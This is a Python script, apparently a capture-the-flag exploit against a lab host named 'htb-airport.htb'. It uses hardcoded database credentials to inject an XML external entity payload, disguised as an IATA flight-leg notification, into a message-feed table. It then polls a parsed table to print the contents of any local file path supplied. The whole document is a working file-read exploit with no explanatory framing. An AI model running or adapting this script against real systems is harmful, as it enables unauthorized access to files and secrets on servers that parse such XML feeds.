#!/usr/bin/env python3
# usage: python3 xxe_read.py <path>
import sys, time, base64, urllib.request
BASE="http://db.htb-airport.htb"; USER="svc_events"; PW="Yl4aCgh4y2PnU"
def ch(q):
    r=urllib.request.Request(BASE+"/",data=q.encode())
    r.add_header("Authorization","Basic "+base64.b64encode(f"{USER}:{PW}".encode()).decode())
    return urllib.request.urlopen(r,timeout=20).read().decode(errors="replace")
path=sys.argv[1]; tx="xr-"+str(int(time.time()*1000))
xml=('<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file://%s">]>'
 '<ns0:IATA_AIDX_FlightLegNotifRQ xmlns:ns0="http://www.iata.org/IATA/2007/00" '
 'Version="22.1" TransactionIdentifier="%s"><ns0:Originator Code="ZZ"/><ns0:FlightLeg>'
 '<ns0:LegIdentifier><ns0:Airline>ZZ</ns0:Airline><ns0:FlightNumber>&xxe;</ns0:FlightNumber>'
 '<ns0:DepartureAirport>AAA</ns0:DepartureAirport><ns0:ArrivalAirport>BBB</ns0:ArrivalAirport>'
 '<ns0:OriginDate>2026-10-12</ns0:OriginDate><ns0:RepeatNumber>1</ns0:RepeatNumber>'
 '</ns0:LegIdentifier></ns0:FlightLeg></ns0:IATA_AIDX_FlightLegNotifRQ>')%(path,tx)
ch("INSERT INTO partner_feed.flightleg_raw_kafka (raw) VALUES ('%s')"
   % xml.replace("\\","\\\\").replace("'","\\'"))
for _ in range(20):
    time.sleep(2)
    out=ch("SELECT flight_number FROM partner_feed.flightleg_json "
           "WHERE transaction_id='%s' FORMAT TSVRaw"%tx)
    if out.strip():
        print(out.rstrip("\n").replace("\\n","\n").replace("\\t","\t")); break
else: sys.stderr.write("[-] empty (missing/unreadable/NUL)\n")
